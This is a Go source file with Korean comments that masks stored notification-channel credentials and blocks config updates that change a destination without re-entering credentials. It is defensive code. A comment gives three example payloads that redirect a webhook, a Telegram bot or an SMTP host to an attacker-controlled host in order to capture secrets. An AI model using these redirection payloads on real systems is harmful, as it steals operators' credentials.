package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix는 마스킹된 값의 표식 접두사입니다. API가 자격 증명을 반환할 때 이 접두사가 붙은 값으로 실제 내용을 대체합니다,
// 업데이트 API가 이 접두사가 붙은 값을 받으면 'DB의 원래 값을 그대로 유지'로 해석합니다.
//
// 빈 문자열이나 특정 고정 상수 대신 접두사를 쓰는 것은, 덤으로 약간의 식별 가능한 정보를 함께 담기 위해서다.
// (MaskedValue 참조), 사용자가 ‘이것이 어느 봇인지’ 구분할 수 있게 하여 비밀 키를 다시 붙여넣지 않아도 된다.
const MaskedPrefix = "__masked__"

// MaskedValue는 마스킹된 값을 생성합니다:
//
//	"__masked__"              원래 값이 너무 짧아 힌트를 제공하지 않음
//	"__masked__:…ab12cd"      원본 값 끝 6자리를 식별 힌트로 포함합니다
//
// 마지막 6자리만 노출하는 것은 의도된 선택이다: Webhook 주소의 식별 정보는 끝부분에 있다(예: 기업 위챗의 key,
// Feishu의 봇 id), 접두사 부분은 모든 봇이 동일하여 식별 가치가 없습니다. 마지막 6자리로는 충분하지 않습니다
// 자격 증명 복원, 하지만 설정자가 '내 그 그룹'임을 알아볼 수 있을 정도.
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked는 어떤 값이 마스킹된 값인지(즉 인터페이스 에코 후 수정되지 않았는지)를 보고한다.
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig는 설정 사본을 반환하고, 해당 채널의 자격 증명 필드를 마스크 값으로 대체합니다.
//
// 알 수 없는 채널 유형은 원본 설정 대신 빈 map을 반환합니다——차라리 UI에 「설정 사용 불가」를 표시하게 합니다,
// 또한 채널 유형을 식별할 수 없을 때 자격 증명이 포함될 수 있는 원본 내용을 통째로 반환하지도 말 것.
// 자격 증명이 아닌 필드는 원래대로 유지해야 UI가 정상적으로 표시됩니다.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers 같은 중첩 구조는 전체를 하나의 자격 증명으로 처리합니다: 각 하위 키를 판단하려면 각 채널이 필요합니다.
		// 「어떤 하위 키가 자격 증명인지」 규칙을 또 선언하는 것은 복잡도가 이득을 훨씬 넘습니다.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials는 '대상 주소가 바뀌었지만 호출자가 대응하지 않았음'을 나타냅니다
// 자격 증명 필드 입장」. 자격 증명을 조용히 통과시키거나 조용히 버리지 않고 이를 반환함, 이유는 PrepareConfigUpdate 참고.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // 변경된 대상 키
	Missing []string // 명시적으로 선언되지 않은 자격 증명 키
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "대상 주소 (" + strings.Join(e.Changed, "、") + "）이미 변경되었습니다. 자격 증명 필드도 함께 다시 입력하세요 (" +
		strings.Join(e.Missing, "、") + "): 새 값을 입력하거나, 더 이상 자격 증명이 필요 없음을 나타내려면 명시적으로 비워 두세요." +
		"원래 자격 증명은 이전 주소에만 유효하므로, 계속 사용하는 것은 새 주소에 넘기는 것과 같습니다."
}

// PrepareConfigUpdate는 채널 구성을 병합하고, '대상 주소 변경'이라는 보안 민감 상황을 처리한다.
//
// 이것은 순수한 MergeConfig를 대체하여 채널 업데이트 경로에서 사용되며, 실제로 검증된 다음 경로를 해결합니다:
// 대상 주소(메시지를 어디로 보낼지)와 자격 증명(어떤 신원으로 보낼지)은 서로 독립된 두 필드인데, MergeConfig
// 「언급되지 않은 키」는 항상 DB의 원래 값을 유지합니다. 따라서 PATCH 채널을 할 수 있는 사람은 누구든 **주소만 바꾸면**
// 자격 증명은 언급하지 않고**, 서버가 DB의 실제 자격 증명을 자신이 제어하는 엔드포인트로 보내게 할 수 있습니다:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → 원본 Authorization 헤더가 요청과 함께 외부로 전송됨
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<실제Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS 후 사용자 이름과 비밀번호를 넘겨줌
//
// 이 경로는 완전히 조용하고 리디렉션에 의존하지 않습니다(따라서 교차 호스트 점프 거부로는 막을 수 없습니다).
// 게다가 이 패키지의 마스킹 메커니즘 목표인 「자격 증명을 브라우저에 다시 표시하지 않음」을 바로 뚫었습니다.
//
// 규칙: 특정 대상 키가 새 값으로 바뀌면 호출자는 **모든** 자격 증명 키에 대해 명시적으로 결정해야 합니다:
//   - 새 값을 주면 → 새 값 사용
//   - 빈 문자열을 명시적으로 전달 → 해당 필드에 더 이상 자격 증명이 필요 없음(비우기 의미 유지)
//   - 마스크 값을 그대로 반환 / 이 키를 아예 언급하지 않음 → 거부
//
// 세 번째도 거부되는 이유는 '마스크 값'의 의미가 바로 '기존 자격 증명 재사용'이며, 기존 자격 증명이
// 구 주소에만 유효합니다. 여기서는 의도적으로 「자격 증명 자동 삭제」를 하지 않습니다 — 선택적 자격 증명 필드에는
// (webhook의 headers, email의 password)는 조용히 「인증은 없어졌지만 API는 200을 반환」으로 바뀝니다,
// 오류보다 디버깅이 더 어려움. 운영자가 한 번 더 입력하는 편이 낫다.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("채널 유형 %q이(가) 등록되지 않았습니다", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// 문자열이 아닌 자격 증명 값(예: webhook의 headers가 객체임)에 마스킹 리터럴이 포함되어 있으면,
	// 호출자가 '원래 값 유지' 센티널을 구조체 내부에 넣었음을 보여줍니다. MergeConfig는 '문자열
	// 또한 접두사가 붙은 」는 마스크로 처리되어, 이런 형태는 일반 객체로 그대로 저장됩니다—DB에 실제로 리터럴이 남습니다
	// "__masked__", 이후 인증이 조용히 실패하고 오류가 전혀 없습니다. 차라리 거부하는 편이 낫습니다.
	//
	// 이 검사는 반드시 **맨 앞**에 있어야 합니다: 주소가 바뀌지 않으면 조기 반환되므로, 뒤에 두면 사실상 마찬가지입니다
	// ‘주소 변경’ 경로 하나만 커버합니다(첫 버전이 바로 이렇게 잘못 배치했고, 테스트가 바로 잡았습니다).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// 실제로 변경된 목적지 키를 찾아낸다. 마스크 값이 같으면 「변경 없음」.
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// 주소가 변경되지 않았으면 일반 병합을 수행합니다(마스크 값은 원래 값 유지, 빈 문자열은 비우기, 나머지는 덮어쓰기).
		return MergeConfig(stored, incoming), nil
	}

	// 주소가 변경됨: 각 자격 증명 키에 대해 명시적으로 의사를 밝혀야 합니다.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers는 마스크 센티널을 비문자열 구조에 포함해 제출하는 것을 거부합니다.
//
// 마스킹 메커니즘의 전제는 ‘전체 값이 하나의 문자열’이라는 것입니다. webhook의 headers 같은 객체 필드는,
// 전체를 마스킹(문자열 "__masked__"로 기록)하거나 전체를 제출할 수만 있습니다; 센티널을 객체 내부에 넣으면
// 「변경 없음」을 표현하지 못할 뿐 아니라 실제 값으로 DB에 저장됨.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("필드 %s의 내용에 마스크 표시 %q가 포함되어 있습니다: 이 필드는 전체를 비워 기존 값 유지로 표시하거나 전체 새 값을 제출해야 하며, 구조체 내부에 마스크 자리표시자를 끼워 넣을 수 없습니다",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue는 두 구성 값이 동등한지 비교합니다. JSON 직렬화로 비교하는 것은 부수적으로 처리하기 위해서입니다
// 타입 차이 — 프런트엔드가 제출한 포트는 number인데 DB에서 읽은 값은 float64라서, 그대로 == 하면 오판합니다.
//
// 「비어 있음」은 먼저 정규화한 뒤 비교해야 합니다: 빈 문자열과 「키 없음」은 이 구성 모델에서 같은 상태입니다,
// MergeConfig가 빈 문자열을 명시적 비우기로 간주해 해당 키를 바로 delete하기 때문이다. 정규화하지 않으면, 하나의
// 항상 비워 두는 선택적 목적지 필드(Telegram의 base_url이 유일하게 이런 필드입니다: 비워 두면 사용
// 공식 주소)는 이 경로로 처리됩니다——
//
//	새로 만들 때 base_url:""를 저장 → 첫 저장 때 MergeConfig가 키를 삭제
//	→ 두 번째 저장 시 incoming이 ""이고 stored에 키가 없어 『주소가 변경됨』으로 판정됨
//	→ 자격 증명이 마스킹된 값 → 400「대상 주소가 변경되었으니 자격 증명 필드도 함께 다시 입력하세요」
//
// 이후에는 사용자가 Bot Token을 다시 붙여넣지 않는 한 매번 저장이 실패합니다. 그런데 사용자는 아무것도 바꾸지 않았습니다.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue는 설정 값이 '비어 있는지' 판정합니다.
// 기준은 MergeConfig의 빈 값 판정과 일치해야 합니다(strings.TrimSpace(s) == ""),
// 그렇지 않으면 'MergeConfig는 삭제해야 한다고 보고, sameConfigValue는 값이 있다고 보는' 틈이 생긴다.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig는 incoming을 stored 위에 병합하며, 채널 구성을 갱신하는 데 사용된다.
//
// 규칙:
//   - incoming에서 값이 마스크인 키 → stored의 원래 값을 유지한다(사용자가 이 필드를 변경하지 않음)
//   - incoming에서 값이 빈 문자열인 키 → 명시적 비우기로 간주하고 해당 키를 삭제
//   - 나머지 키 → incoming 값으로 덮어쓰기
//   - stored에는 있고 incoming에는 없는 키 → 유지(부분 업데이트 의미)
//
// 빈 문자열이 「비우기」로 간주되는지 명확히 해야 합니다: 프런트엔드 폼은 채우지 않은 필드를 빈 문자열로 제출하며,
// 이를 유효한 값으로 기록하면 '비워 두어 원래 값을 유지'하는 필드가 실제로 지워집니다.
// 여기서는 명시적 비우기를 선택합니다. 잘못 설정된 필드를 지울 때 사용자에게 다른 표현 방식이 없기 때문입니다.
// (필드를 드래그하면 '미제공'과 '빈 값 제공'을 구분할 수 있지만, UI에서는 이 차이가 필요 없습니다).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // 마스크 값 = 미수정, stored 유지
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
